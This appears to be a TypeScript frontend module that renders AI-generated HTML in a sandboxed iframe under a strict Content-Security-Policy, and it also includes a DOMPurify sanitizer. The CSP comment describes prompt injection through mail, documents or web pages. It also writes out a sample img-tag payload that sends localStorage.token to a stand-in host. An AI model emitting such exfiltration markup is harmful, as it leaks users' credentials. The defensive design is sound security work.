import DOMPurify from 'dompurify';

/**
 * 预览 iframe 的 CSP。
 *
 * 威胁模型：iframe 里是**模型生成的 HTML**（可被邮件正文 / 知识库文档 /
 * 网页内容提示注入）。配合 iframe 的 sandbox（不含 allow-same-origin），
 * 内容运行在 opaque origin，本已读不到平台存储；CSP 是第二道闸。
 *
 * 关键收紧：
 * - img-src 不再放行 http:/https: 任意域 —— 那是把 token 拼进图片 URL
 *   外带的通道（`<img src="https://evil/x?t=" + localStorage.token>`）。
 *   需要网络图片的站点应改为内联 data:/blob:。
 * - connect-src 'none' 保留：禁止任何 fetch/XHR。
 * - script-src 去掉 'self'（opaque origin 下 'self' 也取不到资源，
 *   留着只会误导），保留 inline + eval 供图表/交互脚本运行。
 */
const HTML_PREVIEW_CSP =
  "default-src 'none'; img-src data: blob:; media-src data: blob:; style-src 'unsafe-inline' data:; script-src 'unsafe-inline' 'unsafe-eval' data: blob:; font-src data: blob:; connect-src 'none'; frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'";

/**
 * Chart.js 以本地文件注入预览 iframe（内网部署要求零外网请求）。
 * 源码在 frontend/public/vendor/chart.umd.min.js，随前端产物一起部署。
 *
 * 注意：opaque origin（无 allow-same-origin）下无法用 `<script src>` 取同源
 * 文件，因此改为**内联**脚本内容（见 getChartJsInline）。
 */
const CHART_JS_URL = '/vendor/chart.umd.min.js';
let chartJsInlinePromise: Promise<string | null> | null = null;

function getChartJsInline(): Promise<string | null> {
  if (!chartJsInlinePromise) {
    chartJsInlinePromise = fetch(CHART_JS_URL)
      .then((resp) => (resp.ok ? resp.text() : null))
      .catch(() => null);
  }
  return chartJsInlinePromise;
}

function hasHtmlShell(source: string): boolean {
  return /<html[\s>]|<!doctype/i.test(source);
}

function needsChartJs(source: string): boolean {
  return /\bnew\s+Chart\s*\(|\bChart\s*\./.test(source) && !/chart(?:\.umd)?(?:\.min)?\.js/i.test(source);
}

function injectInlineScript(source: string, scriptBody: string): string {
  const script = `<script>${scriptBody}</script>`;
  if (/<\/head>/i.test(source)) {
    return source.replace(/<\/head>/i, `${script}</head>`);
  }
  return `${script}${source}`;
}

function stripLocalScriptSrc(html: string): string {
  // Remove <script src="local/path"></script> tags that cannot resolve in
  // a srcdoc iframe.  Relative / absolute paths to local assets would 404.
  // Keep http(s):, data:, and inline scripts untouched.
  return html.replace(
    /<script\s+[^>]*src=["'](?!https?:\/\/|data:)[^"']+["'][^>]*>\s*<\/script>\s*/gi,
    '',
  );
}

function buildDocument(source: string, chartJs: string | null): string {
  const cspMeta = `<meta http-equiv="Content-Security-Policy" content="${HTML_PREVIEW_CSP}" />`;
  const charsetMeta = '<meta charset="utf-8" />';
  let normalized = source.trim();
  if (chartJs && needsChartJs(normalized)) {
    normalized = injectInlineScript(normalized, chartJs);
  }
  normalized = stripLocalScriptSrc(normalized);

  if (!normalized) {
    return `<!DOCTYPE html><html><head>${charsetMeta}${cspMeta}</head><body></body></html>`;
  }

  if (!hasHtmlShell(normalized)) {
    return `<!DOCTYPE html><html><head>${charsetMeta}${cspMeta}</head><body>${normalized}</body></html>`;
  }

  if (/<head[\s>]/i.test(normalized)) {
    return normalized.replace(/<head([^>]*)>/i, `<head$1>${charsetMeta}${cspMeta}`);
  }

  if (/<html[\s>]/i.test(normalized)) {
    return normalized.replace(/<html([^>]*)>/i, `<html$1><head>${charsetMeta}${cspMeta}</head>`);
  }

  return `<!DOCTYPE html><html><head>${charsetMeta}${cspMeta}</head><body>${normalized}</body></html>`;
}

/**
 * 同步版本：不注入 chart.js（兼容旧调用点）。opaque origin 下同源 script
 * 本来也加载不到，因此行为与之前一致；需要图表的调用点请用 async 版本。
 */
export function buildSandboxedHtmlDocument(source: string): string {
  return buildDocument(source, null);
}

/**
 * 异步版本：若内容需要 Chart.js，则把库源码内联进文档（opaque origin 下
 * 唯一可行的注入方式）。建议所有新调用点使用这个。
 */
export async function buildSandboxedHtmlDocumentAsync(source: string): Promise<string> {
  const needs = needsChartJs(source);
  const chartJs = needs ? await getChartJsInline() : null;
  return buildDocument(source, chartJs);
}

export function createObjectUrl(source: string, mimeType: string): string {
  return URL.createObjectURL(new Blob([source], { type: mimeType }));
}

/**
 * HTML sanitizer based on DOMPurify.
 * For announcements rendered via dangerouslySetInnerHTML.
 *
 * Kept deliberately strict (mirrors the previous regex-based behavior):
 * scripts, iframes, embeds, forms and interactive form controls are removed,
 * along with javascript:/data:text/html URLs and event handler attributes.
 */
const SANITIZE_FORBID_TAGS = [
  'script',
  'iframe',
  'object',
  'embed',
  'form',
  'input',
  'button',
  'select',
  'textarea',
];

export function sanitizeHtml(html: string): string {
  if (!html) return '';
  return DOMPurify.sanitize(html, {
    FORBID_TAGS: SANITIZE_FORBID_TAGS,
    FORBID_CONTENTS: ['script', 'style'],
    // Keep for backward compatibility with the legacy regex sanitizer, which
    // did not allow javascript: / data:text/html payloads in href/src.
    ALLOWED_URI_REGEXP:
      /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp|data:image):|[^a-z]|[a-z+.-]+(?:[^a-z+.-:]|$))/i,
  });
}
